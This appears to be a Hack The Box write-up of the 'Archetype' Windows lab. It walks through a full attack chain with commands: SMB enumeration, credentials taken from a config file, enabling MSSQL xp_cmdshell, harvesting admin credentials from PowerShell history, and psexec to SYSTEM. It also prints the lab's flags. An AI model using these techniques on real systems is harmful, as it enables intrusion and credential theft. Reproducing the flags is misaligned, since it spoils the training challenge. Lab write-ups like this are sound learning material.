# Archetype---HackTheBox--Cybersecurity-Learning-Journey
I just solved Archetype on Hack The Box! https://labs.hackthebox.com/achievement/ma chine/3398529/287  #HackTheBox #HTB #CyberSecurity #EthicalHacking #InfoSec #PenTesting

# Hack The Box - Archetype Writeup

## Overview

**Machine:** Archetype
**Platform:** Hack The Box
**Difficulty:** Easy
**Category:** Windows, SMB, MSSQL, Privilege Escalation

---

## Reconnaissance

Started with an Nmap scan to identify open services:

```bash
nmap -sC -sV <TARGET_IP>
```

### Open Ports

| Port | Service              |
| ---- | -------------------- |
| 135  | MSRPC                |
| 139  | NetBIOS              |
| 445  | SMB                  |
| 1433 | Microsoft SQL Server |

---

## SMB Enumeration

Enumerated available SMB shares anonymously:

```bash
smbclient -N -L //<TARGET_IP>
```

Discovered the following share:

```text
backups
```

Connected and downloaded the configuration file:

```bash
smbclient //<TARGET_IP>/backups
get prod.dtsConfig
```

---

## Credential Discovery

Inside `prod.dtsConfig`, credentials were exposed:

```text
Username: ARCHETYPE\sql_svc
Password: M3g4c0rp123
```

---

## MSSQL Access

Connected to Microsoft SQL Server using Impacket:

```bash
python3 examples/mssqlclient.py ARCHETYPE/sql_svc:M3g4c0rp123@<TARGET_IP> -windows-auth
```

Verified privileges:

```sql
SELECT is_srvrolemember('sysadmin');
```

Result:

```text
1
```

The account had **sysadmin** privileges.

---

## Command Execution

Enabled `xp_cmdshell`:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;

EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

Confirmed command execution:

```sql
xp_cmdshell "whoami"
```

Output:

```text
archetype\sql_svc
```

---

## User Flag

Located user flag:

```sql
xp_cmdshell "type C:\Users\sql_svc\Desktop\user.txt"
```

Flag:

```text
3e7b102e78218e935bf3f4951fec21a3
```

---

## Privilege Escalation

Searched PowerShell command history:

```sql
xp_cmdshell "type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
```

Discovered administrator credentials:

```text
administrator
MEGACORP_4dm1n!!
```

---

## SYSTEM Access

Used Impacket PsExec:

```bash
python3 examples/psexec.py administrator:'MEGACORP_4dm1n!!'@<TARGET_IP>
```

Successfully obtained a SYSTEM shell.

Verification:

```cmd
whoami
```

Output:

```text
nt authority\system
```

---

## Root Flag

Retrieved Administrator flag

```cmd
type C:\Users\Administrator\Desktop\root.txt
```

Flag:

```text
<5e7b102e78218e935bf3f4951fec21a8>
```

---

## Skills Learned

* SMB Enumeration
* Sensitive File Discovery
* MSSQL Authentication
* xp_cmdshell Abuse
* Credential Harvesting
* PowerShell History Analysis
* Windows Privilege Escalation
* PsExec Usage
* SYSTEM Shell Acquisition

---

## Conclusion

Archetype is an excellent beginner-friendly Windows machine that demonstrates how exposed configuration files can lead to credential disclosure, database compromise, command execution, and ultimately full SYSTEM access through poor credential management.

Happy Hacking! 🚀

My LinkedIn: [www.linkedin.com/feed/update/urn:li:activity:7469517732640890881/]

My X : [https://x.com/charisma1385/status/2063739903557476447]

---

#HackTheBox #HTB #Archetype #Writeup #CyberSecurity #EthicalHacking #PenetrationTesting #RedTeam #BlueTeam #WindowsSecurity #MSSQL #SMB #PrivilegeEscalation #Impacket #PsExec #CTF #InfoSec #SecurityResearch #Linux #LearningByDoing
